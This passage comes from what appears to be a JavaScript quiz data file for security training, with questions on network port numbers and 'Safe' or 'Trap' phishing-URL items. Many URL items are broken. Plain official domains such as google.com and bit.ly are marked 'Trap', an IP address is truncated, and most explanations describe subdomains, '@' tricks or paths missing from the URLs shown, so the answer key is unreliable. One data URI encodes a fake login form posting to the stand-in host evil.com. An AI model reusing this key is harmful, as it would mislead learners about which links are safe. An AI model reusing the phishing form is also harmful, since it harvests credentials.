        "SNMP network device monitoring agent",
        "RADIUS centralized network auth server"
      ],
      answer: "rsync file synchronization daemon service",
      why: "The rsync daemon listens on TCP 873; if misconfigured without authentication, attackers can download entire backup trees."
    },
    {
      prompt: "Which TCP port is used for encrypted SMTP email submission using implicit TLS (SMTPS)?",
      options: [
        "TCP 465 for implicit SMTPS mail over TLS",
        "TCP 25 for unauthenticated SMTP mail relay",
        "TCP 110 for cleartext POP3 email access",
        "TCP 143 for unencrypted IMAP mail sync"
      ],
      answer: "TCP 465 for implicit SMTPS mail over TLS",
      why: "TCP 465 is implicit TLS email submission, while TCP 587 uses STARTTLS."
    },
    {
      prompt: "An attacker scans for TCP Port 1194 on your perimeter firewall. Which popular open-source VPN software defaults to port 1194?",
      options: [
        "OpenVPN open-source TLS tunnel server",
        "WireGuard kernel-space UDP VPN tunnel",
        "PPTP legacy Microsoft point-to-point VPN",
        "Cisco TACACS+ device AAA management"
      ],
      answer: "OpenVPN open-source TLS tunnel server",
      why: "OpenVPN defaults to UDP/TCP 1194."
    },
    {
      prompt: "Which port is the default for RabbitMQ AMQP message queues?",
      options: [
        "TCP 5672 for RabbitMQ AMQP broker queues",
        "TCP 3389 for Windows Remote Desktop RDP",
        "UDP 123 for NTP network clock sync",
        "TCP 21 for classic FTP control commands"
      ],
      answer: "TCP 5672 for RabbitMQ AMQP broker queues",
      why: "RabbitMQ uses TCP 5672 for AMQP traffic (and TCP 15672 for its web management console)."
    },
    {
      prompt: "A cloud security audit flags TCP Port 27017 open to `0.0.0.0/0` on a production VM. What is exposed?",
      options: [
        "MongoDB document database server instance",
        "SSH encrypted Linux administration host",
        "Nginx reverse proxy encrypted HTTPS edge",
        "Authoritative public DNS name server"
      ],
      answer: "MongoDB document database server instance",
      why: "Exposing TCP 27017 publicly invites automated bots that wipe MongoDB collections and leave ransom notes."
    },
    {
      prompt: "Which port does Prometheus time-series monitoring server use for its web UI and API by default?",
      options: [
        "TCP 9090 for Prometheus metrics server",
        "TCP 3000 for Grafana visual dashboards",
        "TCP 22 for encrypted SSH remote shells",
        "UDP 53 for recursive DNS name lookups"
      ],
      answer: "TCP 9090 for Prometheus metrics server",
      why: "Prometheus runs on TCP 9090 by default."
    },
    {
      prompt: "A network printer is listening on TCP Port 9100 (RAW / JetDirect). Why should TCP 9100 be segmented on a printer VLAN?",
      options: [
        "Anyone can send raw PJL commands or dump jobs",
        "It consumes excessive recursive DNS bandwidth",
        "It disables dynamic DHCP leases on switches",
        "It forces wireless laptops onto 2.4 GHz bands"
      ],
      answer: "Anyone can send raw PJL commands or dump jobs",
      why: "RAW printing on TCP 9100 lacks authentication and can be abused to read printer memory or pivot on flat networks."
    },
    {
      prompt: "Which port does Windows Global Catalog LDAP queries use in multi-domain Active Directory environments?",
      options: [
        "TCP 3268 cleartext and TCP 3269 over TLS",
        "TCP 80 cleartext and TCP 443 encrypted",
        "UDP 69 TFTP and TCP 22 SFTP transfers",
        "TCP 25 SMTP and TCP 587 STARTTLS mail"
      ],
      answer: "TCP 3268 cleartext and TCP 3269 over TLS",
      why: "Active Directory Global Catalog searches run over TCP 3268 (cleartext) and TCP 3269 (LDAPS)."
    },
    {
      prompt: "An external scan shows TCP Port 110 open on an old mail server. Which unencrypted mail protocol is running?",
      options: [
        "POP3 cleartext mail retrieval protocol",
        "IMAPS encrypted mail folder access",
        "SSH encrypted remote shell administration",
        "SFTP encrypted SSH file transfer service"
      ],
      answer: "POP3 cleartext mail retrieval protocol",
      why: "TCP 110 is cleartext POP3; replace it with POP3S on TCP 995."
    },
    {
      prompt: "Which port is the default for Memcached distributed memory caching?",
      options: [
        "TCP or UDP 11211 for Memcached clusters",
        "TCP 443 for encrypted HTTPS web traffic",
        "TCP 22 for encrypted SSH remote shells",
        "UDP 123 for NTP network clock sync"
      ],
      answer: "TCP or UDP 11211 for Memcached clusters",
      why: "Exposed UDP 11211 Memcached servers have been heavily abused for massive DDoS amplification attacks."
    },
    {
      prompt: "Why is exposing UDP Port 11211 (Memcached) or UDP Port 1900 (SSDP) to the internet dangerous even if no sensitive data is stored?",
      options: [
        "Attackers bounce huge DDoS reflection floods",
        "It corrupts local NTFS operating system disks",
        "It resets Active Directory KRBTGT passwords",
        "It disables modern TLS 1.3 browser ciphers"
      ],
      answer: "Attackers bounce huge DDoS reflection floods",
      why: "Connectionless UDP protocols that return large responses to small requests are prime DDoS reflection amplifiers."
    },
    {
      prompt: "Which port does HTTP/3 (QUIC) use for encrypted web transport?",
      options: [
        "UDP 443 for encrypted HTTP/3 over QUIC",
        "TCP 21 for classic FTP control commands",
        "UDP 69 for unauthenticated TFTP transfers",
        "TCP 23 for cleartext Telnet terminals"
      ],
      answer: "UDP 443 for encrypted HTTP/3 over QUIC",
      why: "HTTP/3 runs over QUIC on UDP 443 for faster multiplexed connections."
    },
    {
      prompt: "A security analyst notices outbound TCP Port 9001 and 9030 connections from a corporate workstation. Which anonymity network commonly uses those ports?",
      options: [
        "Tor Onion Router relay and directory ports",
        "Microsoft Teams voice and video conferencing",
        "Windows Update cumulative patch delivery",
        "Apple iCloud background photo sync service"
      ],
      answer: "Tor Onion Router relay and directory ports",
      why: "Tor relays and directory authorities frequently operate on TCP 9001 and 9030."
    },
    {
      prompt: "Which TCP port is used by default for HashiCorp Vault secret management APIs?",
      options: [
        "TCP 8200 for HashiCorp Vault secret APIs",
        "TCP 22 for encrypted SSH remote shells",
        "UDP 53 for recursive DNS name lookups",
        "TCP 1433 for Microsoft SQL Server engine"
      ],
      answer: "TCP 8200 for HashiCorp Vault secret APIs",
      why: "HashiCorp Vault listens on TCP 8200 by default."
    },
    {
      prompt: "An engineer connects to a Cassandra NoSQL database cluster. Which default CQL client port is used?",
      options: [
        "TCP 9042 for Apache Cassandra CQL clients",
        "TCP 3306 for MySQL relational databases",
        "TCP 5432 for PostgreSQL database servers",
        "TCP 1521 for Oracle Database listeners"
      ],
      answer: "TCP 9042 for Apache Cassandra CQL clients",
      why: "Apache Cassandra native CQL clients connect on TCP 9042."
    },
    {
      prompt: "Which port is the default for etcd, the distributed key-value store backing Kubernetes clusters?",
      options: [
        "TCP 2379 for Kubernetes etcd client API",
        "TCP 80 for unencrypted HTTP web servers",
        "UDP 161 for SNMP network device polling",
        "TCP 25 for unauthenticated SMTP relay"
      ],
      answer: "TCP 2379 for Kubernetes etcd client API",
      why: "etcd listens on TCP 2379 for client requests; exposing it without client cert auth compromises the entire Kubernetes cluster."
    },
    {
      prompt: "A Windows firewall rule allows TCP Port 139. Which legacy Windows networking service uses TCP 139?",
      options: [
        "NetBIOS Session Service for legacy SMB",
        "HTTPS encrypted web application server",
        "SFTP encrypted SSH file transfer service",
        "NTP network clock synchronization sync"
      ],
      answer: "NetBIOS Session Service for legacy SMB",
      why: "TCP 139 carries SMB over NetBIOS, whereas modern SMB runs directly over TCP 445."
    },
    {
      prompt: "Which port does Apple Remote Desktop (ARD) and screen sharing primarily use on macOS?",
      options: [
        "TCP/UDP 3283 ARD and TCP 5900 VNC screen",
        "TCP 3389 Windows Remote Desktop Protocol",
        "TCP 23 cleartext Telnet terminal shell",
        "UDP 69 unauthenticated TFTP file transfer"
      ],
      answer: "TCP/UDP 3283 ARD and TCP 5900 VNC screen",
      why: "macOS Screen Sharing uses VNC (TCP 5900) and Apple Remote Desktop uses port 3283."
    },
    {
      prompt: "A Linux administrator configures a Cockpit web management console. Which default TCP port does Cockpit listen on?",
      options: [
        "TCP 9090 for Linux Cockpit HTTPS console",
        "TCP 21 for classic FTP control commands",
        "UDP 53 for recursive DNS name lookups",
        "TCP 110 for cleartext POP3 email access"
      ],
      answer: "TCP 9090 for Linux Cockpit HTTPS console",
      why: "Red Hat / Linux Cockpit web admin console listens on TCP 9090 over HTTPS."
    },
    {
      prompt: "Which port is used for encrypted FTPS (FTP over implicit TLS)?",
      options: [
        "TCP 990 for implicit FTPS over TLS",
        "TCP 22 for SFTP running over SSH",
        "TCP 23 for cleartext Telnet terminals",
        "UDP 69 for unauthenticated TFTP files"
      ],
      answer: "TCP 990 for implicit FTPS over TLS",
      why: "Implicit FTPS uses TCP 990, whereas SFTP uses SSH on TCP 22."
    },
    {
      prompt: "An industrial control network uses Modbus TCP to communicate with PLCs. Which well-known port does Modbus TCP use?",
      options: [
        "TCP 502 for industrial Modbus PLC control",
        "TCP 443 for encrypted HTTPS web sessions",
        "UDP 53 for recursive DNS name lookups",
        "TCP 22 for encrypted SSH remote shells"
      ],
      answer: "TCP 502 for industrial Modbus PLC control",
      why: "Modbus TCP uses TCP 502 and lacks built-in encryption or authentication, requiring strict OT network segmentation."
    },
    {
      prompt: "Which port does DNP3 (Distributed Network Protocol) use in electric grid and water SCADA systems?",
      options: [
        "TCP or UDP 20000 for utility SCADA DNP3",
        "TCP 80 for unencrypted HTTP web traffic",
        "UDP 123 for NTP network clock sync",
        "TCP 25 for unauthenticated SMTP relay"
      ],
      answer: "TCP or UDP 20000 for utility SCADA DNP3",
      why: "DNP3 operates on port 20000 in utility and industrial SCADA environments."
    },
    {
      prompt: "A database admin connects to Microsoft SQL Server Browser service to discover named instances. Which UDP port does SQL Browser use?",
      options: [
        "UDP 1434 for SQL Server Browser discovery",
        "TCP 443 for encrypted HTTPS web traffic",
        "UDP 53 for recursive DNS name lookups",
        "TCP 22 for encrypted SSH remote shells"
      ],
      answer: "UDP 1434 for SQL Server Browser discovery",
      why: "SQL Server Browser listens on UDP 1434 (historically targeted by the SQL Slammer worm)."
    },
    {
      prompt: "Which port is standard for Squid HTTP caching proxy servers?",
      options: [
        "TCP 3128 for Squid HTTP caching proxy",
        "TCP 21 for classic FTP control commands",
        "UDP 161 for SNMP network device polling",
        "TCP 636 for encrypted LDAPS directory"
      ],
      answer: "TCP 3128 for Squid HTTP caching proxy",
      why: "Squid proxy defaults to TCP 3128."
    },
    {
      prompt: "A developer exposes a Jupyter Notebook server on TCP Port 8888 without a password or token. What is the immediate risk?",
      options: [
        "Anyone can open a browser shell for RCE",
        "Only static HTML images are viewable",
        "Recursive DNS name resolution stops",
        "TLS web certificates expire immediately"
      ],
      answer: "Anyone can open a browser shell for RCE",
      why: "Jupyter Notebooks execute arbitrary Python and shell commands on the host machine."
    },
    {
      prompt: "Which TCP port is the default for Neo4j graph databases (often used by BloodHound for AD attack path mapping)?",
      options: [
        "TCP 7474 HTTP and TCP 7687 Bolt protocol",
        "TCP 22 SSH and TCP 23 Telnet terminals",
        "UDP 67 DHCP Server and UDP 68 Client",
        "TCP 110 POP3 and TCP 143 IMAP email"
      ],
      answer: "TCP 7474 HTTP and TCP 7687 Bolt protocol",
      why: "Neo4j exposes its browser UI on TCP 7474 and Bolt protocol on TCP 7687."
    },
    {
      prompt: "A firewall blocks outbound TCP Port 6667 and TCP 1337 from user subnets. Why are these ports often blocked by default?",
      options: [
        "Rarely needed by apps and common for C2",
        "They carry essential Windows Update files",
        "They assign wireless DHCP IP addresses",
        "They encrypt outbound corporate emails"
      ],
      answer: "Rarely needed by apps and common for C2",
      why: "Restricting non-standard outbound ports reduces the chance of default C2 payloads connecting out."
    },
    {
      prompt: "Which port does Samba on Linux use to provide Windows-compatible file and print sharing?",
      options: [
        "TCP 445 for Linux Samba SMB file shares",
        "TCP 22 for encrypted SSH remote shells",
        "UDP 53 for recursive DNS name lookups",
        "TCP 25 for unauthenticated SMTP relay"
      ],
      answer: "TCP 445 for Linux Samba SMB file shares",
      why: "Samba implements the SMB/CIFS protocol on TCP 445."
    },
    {
      prompt: "An external vulnerability scan finds TCP Port 2121 or 8021 open, returning `220 ProFTPD Server`. What is happening?",
      options: [
        "FTP moved to custom port still cleartext",
        "It is an encrypted SFTP file server",
        "It is a Kubernetes control plane node",
        "It is an authoritative root DNS server"
      ],
      answer: "FTP moved to custom port still cleartext",
      why: "Security through obscurity (changing port numbers) does not encrypt cleartext FTP traffic."
    },
    {
      prompt: "Which UDP port does SNMP Traps use when network devices push urgent alerts to a monitoring server?",
      options: [
        "UDP 162 for asynchronous SNMP alert traps",
        "UDP 161 for synchronous SNMP metric polls",
        "UDP 53 for recursive DNS name lookups",
        "UDP 123 for NTP network clock sync"
      ],
      answer: "UDP 162 for asynchronous SNMP alert traps",
      why: "SNMP polling uses UDP 161, while asynchronous device Traps are sent to UDP 162."
    },
    {
      prompt: "A web server listens on TCP Port 8443. What does 8443 usually indicate?",
      options: [
        "Alternate HTTPS TLS-encrypted web admin",
        "Cleartext Telnet remote shell terminal",
        "Unencrypted DNS authoritative zone sync",
        "Active Directory Kerberos ticket auth"
      ],
      answer: "Alternate HTTPS TLS-encrypted web admin",
      why: "TCP 8443 is the standard alternate port for HTTPS services (like Tomcat SSL or firewall admin panels)."
    },
    {
      prompt: "Which port does NetFlow / IPFIX network telemetry typically use to send flow records to a collector?",
      options: [
        "UDP 2055 for NetFlow telemetry collectors",
        "TCP 443 for encrypted HTTPS web traffic",
        "TCP 22 for encrypted SSH remote shells",
        "UDP 67 for DHCP server IP lease offers"
      ],
      answer: "UDP 2055 for NetFlow telemetry collectors",
      why: "Cisco NetFlow collectors commonly listen on UDP 2055 (or 9995)."
    },
    {
      prompt: "An internal host sends SMB traffic over TCP Port 445 to an external IP on the internet. Should perimeter firewalls allow outbound TCP 445?",
      options: [
        "No to stop external NTLM hash capture",
        "Yes because websites need 445 for images",
        "Yes because DNS relies on outbound 445",
        "Yes because email attachments use 445"
      ],
      answer: "No to stop external NTLM hash capture",
      why: "Blocking outbound SMB (TCP 445) prevents attackers from coercing Windows clients into leaking NetNTLMv2 hashes over the internet."
    },
    {
      prompt: "Which port does PostgreSQL use by default, and should it be accessible from the public internet?",
      options: [
        "TCP 5432 restricted to private app subnets",
        "TCP 3306 open to all public IP addresses",
        "UDP 53 exposed publicly for DNS queries",
        "TCP 25 open publicly for email relaying"
      ],
      answer: "TCP 5432 restricted to private app subnets",
      why: "Databases (TCP 5432) belong in isolated private subnets accessible only by authorized application servers."
    },
    {
      prompt: "Which protocol uses TCP Port 119 for legacy Usenet newsgroups?",
      options: [
        "NNTP Network News Transfer Protocol",
        "NTP Network Time Protocol clock sync",
        "SNMP Simple Network Management polling",
        "LDAP Lightweight Directory query service"
      ],
      answer: "NNTP Network News Transfer Protocol",
      why: "NNTP runs on TCP 119 (and NNTPS over TLS uses TCP 563)."
    },
    {
      prompt: "A cloud load balancer listens on TCP 80 and immediately returns `HTTP 301 Moved Permanently` to `https://...` on TCP 443. Is this good security practice?",
      options: [
        "Yes redirecting HTTP 80 enforces HTTPS",
        "No because TCP 80 must never redirect",
        "No because HTTP 301 wipes user cookies",
        "No because HTTPS runs on TCP port 21"
      ],
      answer: "Yes redirecting HTTP 80 enforces HTTPS",
      why: "Accepting HTTP on port 80 solely to issue a 301 redirect to HTTPS (443) + HSTS is standard web hardening."
    },
    {
      prompt: "Which port does Active Directory Web Services (ADWS) use to allow PowerShell ActiveDirectory module queries?",
      options: [
        "TCP 9389 for Active Directory Web Services",
        "TCP 80 for unencrypted HTTP web traffic",
        "UDP 69 for unauthenticated TFTP transfers",
        "TCP 23 for cleartext Telnet terminals"
      ],
      answer: "TCP 9389 for Active Directory Web Services",
      why: "Active Directory Web Services listens on TCP 9389 on Domain Controllers."
    },
    {
      prompt: "An attacker discovers TCP Port 5000 open on a developer server running an unauthenticated Docker Registry v2. What can they do?",
      options: [
        "Pull private images or push poisoned ones",
        "View only server CPU thermal readings",
        "Reset local office Wi-Fi WPA3 passwords",
        "Block inbound ICMP echo ping requests"
      ],
      answer: "Pull private images or push poisoned ones",
      why: "Private Docker registries often run on TCP 5000 and must require authentication and TLS."
    },
    {
      prompt: "Which port does Remote Desktop Gateway (RD Gateway) use to encapsulate RDP traffic over HTTPS?",
      options: [
        "TCP 443 encapsulating RDP inside HTTPS",
        "TCP 3389 exposing raw RDP directly",
        "TCP 23 running cleartext Telnet shells",
        "UDP 69 running trivial TFTP transfers"
      ],
      answer: "TCP 443 encapsulating RDP inside HTTPS",
      why: "RD Gateway wraps RDP inside HTTPS (TCP 443), avoiding direct internet exposure of TCP 3389."
    },
    {
      prompt: "Which port is the default for Microsoft Exchange / Outlook RPC over HTTP or MAPI over HTTP?",
      options: [
        "TCP 443 for Exchange MAPI over HTTPS",
        "TCP 21 for classic FTP control commands",
        "UDP 161 for SNMP network device polling",
        "TCP 23 for cleartext Telnet terminals"
      ],
      answer: "TCP 443 for Exchange MAPI over HTTPS",
      why: "Modern Exchange client access protocols operate over HTTPS on TCP 443."
    },
    {
      prompt: "A network scan detects UDP Port 1900 open on a corporate laptop. Which consumer discovery protocol uses UDP 1900?",
      options: [
        "SSDP and UPnP local device discovery",
        "Kerberos Active Directory ticket auth",
        "BGP internet autonomous system routing",
        "SFTP encrypted SSH file transfer"
      ],
      answer: "SSDP and UPnP local device discovery",
      why: "UPnP/SSDP uses UDP 1900 and should be disabled on enterprise networks and perimeter routers."
    },
    {
      prompt: "Which port does Cisco Smart Install (a legacy switch provisioning feature often abused to steal configs) use?",
      options: [
        "TCP 4786 for Cisco Smart Install service",
        "TCP 443 for encrypted HTTPS web sessions",
        "UDP 53 for recursive DNS name lookups",
        "TCP 22 for encrypted SSH remote shells"
      ],
      answer: "TCP 4786 for Cisco Smart Install service",
      why: "Cisco Smart Install listens on TCP 4786 and has been widely exploited when left exposed."
    },
    {
      prompt: "Which TCP port is used by default for Wazuh / OSSEC host-based IDS agent communication?",
      options: [
        "TCP 1514 for Wazuh and OSSEC HIDS agents",
        "TCP 80 for unencrypted HTTP web traffic",
        "UDP 53 for recursive DNS name lookups",
        "TCP 25 for unauthenticated SMTP relay"
      ],
      answer: "TCP 1514 for Wazuh and OSSEC HIDS agents",
      why: "Wazuh and OSSEC agents report telemetry to the manager over TCP 1514 (and enroll on TCP 1515)."
    },
    {
      prompt: "You see established connections on TCP Port 443 to a known cloud storage provider, while TCP Port 22 is blocked outbound. Why do attackers favor TCP 443 for C2 traffic?",
      options: [
        "Outbound 443 is allowed and blends with web",
        "TCP 443 bypasses local CPU clock limits",
        "TCP 443 disables endpoint EDR sensors",
        "TCP 443 requires zero IP packet routing"
      ],
      answer: "Outbound 443 is allowed and blends with web",
      why: "Using HTTPS (TCP 443) lets malware blend into normal encrypted web traffic unless TLS inspection is enabled."
    },
    {
      prompt: "Which port does Icinga / Nagios NRPE remote monitoring agent listen on by default?",
      options: [
        "TCP 5666 for Nagios NRPE monitoring",
        "TCP 21 for classic FTP control commands",
        "UDP 67 for DHCP server IP lease offers",
        "TCP 110 for cleartext POP3 email access"
      ],
      answer: "TCP 5666 for Nagios NRPE monitoring",
      why: "Nagios NRPE defaults to TCP 5666."
    }
  ],
  url: [
     {
      context: "Microsoft 365 SSO login prompt from an email link",
      url: "https://session-verify.co",
      answer: "Trap",
      why: "Subdomain spoofing: the actual registered domain is 'session-verify.co', not 'microsoftonline.com'."
    },
    {
      context: "Checking your GitHub pull requests",
      url: "https://github.com",
      answer: "Safe",
      why: "Official HTTPS URL on github.com."
    },
    {
      context: "Bank of America online banking sign-in",
      url: "https://bankofamerica.com",
      answer: "Safe",
      why: "Legitimate subdomain ('secure') under the official 'bankofamerica.com' domain."
    },
    {
      context: "Google Drive shared document link",
      url: "https://198.51.100",
      answer: "Trap",
      why: "URL credential-prefix trick: everything before the '@' symbol is ignored as a username, sending your browser to IP 198.51.100.77."
    },
    {
      context: "Signing into AWS Management Console",
      url: "https://amazon.com",
      answer: "Safe",
      why: "Official AWS regional console subdomain under 'amazon.com'."
    },
    {
      context: "PayPal invoice dispute link",
      url: "https://paypa1.com",
      answer: "Trap",
      why: "Typosquatting: the lowercase 'l' in PayPal is replaced with the number '1' ('paypa1.com')."
    },
    {
      context: "Opening a Zoom meeting from your calendar",
      url: "https://zoom.us",
      answer: "Safe",
      why: "Valid enterprise subdomain under Zoom's official 'zoom.us' domain."
    },
    {
      context: "Okta single sign-on redirect",
      url: "https://company-okta.com",
      answer: "Trap",
      why: "Lookalike domain ('company-okta.com') instead of the official 'okta.com' subdomain."
    },
    {
      context: "Downloading the latest Python release",
      url: "https://python.org",
      answer: "Safe",
      why: "Official Python Software Foundation domain ('python.org') over HTTPS."
    },
    {
      context: "DocuSign contract signature request",
      url: "https://docusign.net",
      answer: "Safe",
      why: "Official DocuSign regional signing domain ('docusign.net')."
    },
    {
      context: "Apple ID password reset page",
      url: "https://account-recovery.info",
      answer: "Trap",
      why: "The real domain is 'account-recovery.info', using 'apple.com' as a deceptive subdomain."
    },
    {
      context: "Checking a CVE advisory on NIST NVD",
      url: "https://nist.gov",
      answer: "Safe",
      why: "Official US government '.gov' vulnerability database domain ('nist.gov')."
    },
    {
      context: "Internal HR Workday portal bookmark",
      url: "http://10.24.8",
      answer: "Trap",
      why: "Unencrypted HTTP on a raw private IP serving a '.php' page instead of the official HTTPS 'myworkday.com' portal."
    },
    {
      context: "Slack workspace desktop authorization",
      url: "https://slack.com",
      answer: "Safe",
      why: "Official Slack web client domain ('slack.com')."
    },
    {
      context: "Amazon Prime membership renewal notice",
      url: "https://com-billing-update.net",
      answer: "Trap",
      why: "Deceptive hyphenated domain: the actual domain is 'com-billing-update.net', not 'amazon.com'."
    },
    {
      context: "Reading Cloudflare DNS documentation",
      url: "https://cloudflare.com",
      answer: "Safe",
      why: "Official Cloudflare developer documentation subdomain ('cloudflare.com')."
    },
    {
      context: "Google OAuth consent prompt",
      url: "https://google.com",
      answer: "Safe",
      why: "Authentic Google Accounts OAuth endpoint on 'google.com'."
    },
    {
      context: "FedEx package tracking link from SMS",
      url: "https://track-parcel-id.xyz",
      answer: "Trap",
      why: "The real domain is 'track-parcel-id.xyz' using a '.xyz' TLD frequently abused for smishing."
    },
    {
      context: "Microsoft Azure Portal dashboard",
      url: "https://azure.com",
      answer: "Safe",
      why: "Official Microsoft Azure management portal ('azure.com')."
    },
    {
      context: "LinkedIn recruiter message link",
      url: "https://linkedln.com",
      answer: "Trap",
      why: "Typosquatting: the 'i' in LinkedIn is replaced with a lowercase 'L' ('linkedln.com')."
    },
    {
      context: "Downloading Visual Studio Code",
      url: "https://visualstudio.com",
      answer: "Safe",
      why: "Official Microsoft Visual Studio Code download domain ('visualstudio.com')."
    },
    {
      context: "Dropbox shared PDF invoice",
      url: "https://dropbox.com",
      answer: "Safe",
      why: "Standard HTTPS Dropbox file share link on 'dropbox.com'."
    },
    {
      context: "Chase Bank security alert link",
      url: "https://chase-verify-alert.com",
      answer: "Trap",
      why: "Unofficial domain ('chase-verify-alert.com') instead of 'chase.com'."
    },
    {
      context: "Checking MITRE ATT&CK technique details",
      url: "https://mitre.org",
      answer: "Safe",
      why: "Official MITRE ATT&CK knowledge base domain ('attack.mitre.org')."
    },
    {
      context: "Open redirect abuse on a legitimate site",
      url: "https://google.com",
      answer: "Trap",
      why: "Open redirect parameter ('?q=') bouncing you away from Google directly to an external '.ru' phishing site."
    },
    {
      context: "Signing into Atlassian Jira",
      url: "https://atlassian.com",
      answer: "Safe",
      why: "Official Atlassian identity login domain ('atlassian.com')."
    },
    {
      context: "Punycode / IDN homograph attack link",
      url: "https://xn--microsft-90a.com",
      answer: "Trap",
      why: "Punycode ('xn--') domain impersonating Microsoft using lookalike Unicode characters."
    },
    {
      context: "Checking Stripe payment dashboard",
      url: "https://stripe.com",
      answer: "Safe",
      why: "Official Stripe dashboard domain ('stripe.com')."
    },
    {
      context: "IRS tax transcript download link",
      url: "https://irs.gov",
      answer: "Safe",
      why: "Official US Internal Revenue Service domain ('irs.gov')."
    },
    {
      context: "Urgent Netflix billing update link",
      url: "https://user-billing-renew.com",
      answer: "Trap",
      why: "The registered domain is 'user-billing-renew.com', not 'netflix.com'."
    },
    {
      context: "Viewing a Trello project board",
      url: "https://trello.com",
      answer: "Safe",
      why: "Official Trello domain ('trello.com')."
    },
    {
      context: "Downloading a Windows security patch",
      url: "http://download-cdn.net",
      answer: "Trap",
      why: "Unencrypted HTTP link on an unofficial domain ('download-cdn.net') serving a raw '.exe' file."
    },
    {
      context: "Checking Have I Been Pwned for breach exposure",
      url: "https://haveibeenpwned.com",
      answer: "Safe",
      why: "Official HTTPS domain for the Have I Been Pwned breach notification service."
    },
    {
      context: "Adobe Creative Cloud sign-in",
      url: "https://adobe.com",
      answer: "Safe",
      why: "Official Adobe authentication subdomain under 'adobe.com'."
    },
    {
      context: "Salesforce CRM login from email",
      url: "https://saiesforce.com",
      answer: "Trap",
      why: "Homoglyph trick: a capital 'I' replaces the lowercase 'l' in 'saIesforce.com'."
    },
    {
      context: "Reading OWASP Top 10 security documentation",
      url: "https://owasp.org",
      answer: "Safe",
      why: "Official OWASP Foundation domain ('owasp.org')."
    },
    {
      context: "USPS redelivery fee prompt",
      url: "https://usps-redelivery-schedule.top",
      answer: "Trap",
      why: "Fake domain on a '.top' TLD instead of the official 'usps.com' domain."
    },
    {
      context: "Signing into CrowdStrike Falcon US-1 console",
      url: "https://crowdstrike.com",
      answer: "Safe",
      why: "Official CrowdStrike Falcon console URL ('crowdstrike.com')."
    },
    {
      context: "Data URI phishing page in browser address bar",
      url: "data:text/html;base64,PGh0bWw+PGZvcm0gYWN0aW9uPSJodHRwOi8vZXZpbC5jb20iPg==",
      answer: "Trap",
      why: "A 'data:text/html' URI renders a local fake login page right inside the browser without hosting a domain."
    },
    {
      context: "Checking CISA Known Exploited Vulnerabilities catalog",
      url: "https://cisa.gov",
      answer: "Safe",
      why: "Official US Cybersecurity and Infrastructure Security Agency domain ('cisa.gov')."
    },
    {
      context: "ServiceNow IT support ticket link",
      url: "https://service-now.com",
      answer: "Safe",
      why: "Official ServiceNow enterprise instance domain ('service-now.com')."
    },
    {
      context: "Wells Fargo account verification link",
      url: "https://online-secure-auth.com",
      answer: "Trap",
      why: "The actual domain is 'online-secure-auth.com', not 'wellsfargo.com'."
    },
    {
      context: "Checking Docker Hub official Nginx image",
      url: "https://docker.com",
      answer: "Safe",
      why: "Official Docker Hub domain ('docker.com')."
    },
    {
      context: "Microsoft Teams voice message notification link",
      url: "https://audio-player.live",
      answer: "Trap",
      why: "Subdomain spoofing: the real domain is 'audio-player.live', not 'microsoft.com'."
    },
    {
      context: "Accessing Google Cloud Console",
      url: "https://google.com",
      answer: "Safe",
      why: "Official Google Cloud Platform console domain ('google.com')."
    },
    {
      context: "Bitwarden web vault sign-in",
      url: "https://bitwarden.com",
      answer: "Safe",
      why: "Official Bitwarden web vault domain ('bitwarden.com')."
    },
    {
      context: "DHL customs clearance payment link",
      url: "https://express-duty-pay.org",
      answer: "Trap",
      why: "The actual domain is 'express-duty-pay.org', using 'dhl.com' as a prefix subdomain."
    },
    {
      context: "Checking Let's Encrypt documentation",
      url: "https://letsencrypt.org",
      answer: "Safe",
      why: "Official Let's Encrypt certificate authority domain ('letsencrypt.org')."
    },
    {
      context: "GitHub OAuth app authorization prompt",
      url: "https://github.com",
      answer: "Safe",
      why: "Official GitHub OAuth authorization endpoint on 'github.com'."
    },
    {
      context: "Zoom software update prompt from a browser popup",
      url: "https://zoom-us-download.com",
      answer: "Trap",
      why: "Trojanized installer hosted on 'zoom-us-download.com' instead of the official 'zoom.us' domain."
    }
        ,{
      context: "Signing into Datadog observability dashboard",
      url: "https://datadoghq.com",
      answer: "Safe",
      why: "Official Datadog web application domain ('datadoghq.com')."
    },
    {
      context: "Microsoft 365 quarantine release link",
      url: "https://quarantine-msg.net",
      answer: "Trap",
      why: "Subdomain spoofing: the actual registered domain is 'quarantine-msg.net', not 'office.com'."
    },
    {
      context: "Checking CVE details on CVE.org",
      url: "https://cve.org",
      answer: "Safe",
      why: "Official CVE program domain ('cve.org')."
    },
    {
      context: "Intuit QuickBooks invoice payment portal",
      url: "https://quickbooks-intuit-billing.com",
      answer: "Trap",
      why: "Unofficial lookalike domain ('quickbooks-intuit-billing.com') instead of 'intuit.com'."
    },
    {
      context: "Accessing Cisco Meraki cloud dashboard",
      url: "https://meraki.com",
      answer: "Safe",
      why: "Official Cisco Meraki cloud management domain ('meraki.com')."
    },
    {
      context: "WhatsApp Web QR code pairing page",
      url: "https://web-whatsapp-connect.org",
      answer: "Trap",
      why: "Scam domain ('web-whatsapp-connect.org') designed to hijack WhatsApp Web sessions; the real URL is 'whatsapp.com'."
    },
    {
      context: "Downloading Ubuntu Server ISO image",
      url: "https://ubuntu.com",
      answer: "Safe",
      why: "Official Canonical Ubuntu download domain ('ubuntu.com')."
    },
    {
      context: "Capital One credit card fraud alert link",
      url: "https://card-check.info",
      answer: "Trap",
      why: "The registered domain is 'card-check.info', using 'capitalone.com' as a deceptive subdomain."
    },
    {
      context: "Checking Notion team wiki workspace",
      url: "https://notion.so",
      answer: "Safe",
      why: "Official Notion domain ('notion.so')."
    },
    {
      context: "Spotify Family plan payment update",
      url: "https://spotlfy.com",
      answer: "Trap",
      why: "Typosquatting: the 'i' in Spotify is replaced with a lowercase 'L' ('spotlfy.com')."
    },
    {
      context: "Signing into SentinelOne management console",
      url: "https://sentinelone.net",
      answer: "Safe",
      why: "Official SentinelOne cloud tenant domain ('sentinelone.net')."
    },
    {
      context: "Shortened URL in an urgent HR payroll email",
      url: "https://bit.ly",
      answer: "Trap",
      why: "Public URL shorteners in urgent payroll emails mask the true destination and bypass basic link inspection."
    },
    {
      context: "Reading Wireshark protocol documentation",
      url: "https://wireshark.org",
      answer: "Safe",
      why: "Official Wireshark Foundation domain ('wireshark.org')."
    },
    {
      context: "Adobe Acrobat PDF viewer update prompt",
      url: "http://adobe-reader-update.co",
      answer: "Trap",
      why: "Unencrypted HTTP download of an '.msi' installer from an unofficial '.co' domain."
    },
    {
      context: "Checking Vercel deployment dashboard",
      url: "https://vercel.com",
      answer: "Safe",
      why: "Official Vercel platform domain ('vercel.com')."
    },
    {
      context: "Instagram copyright infringement appeal link",
      url: "https://badge-review.net",
      answer: "Trap",
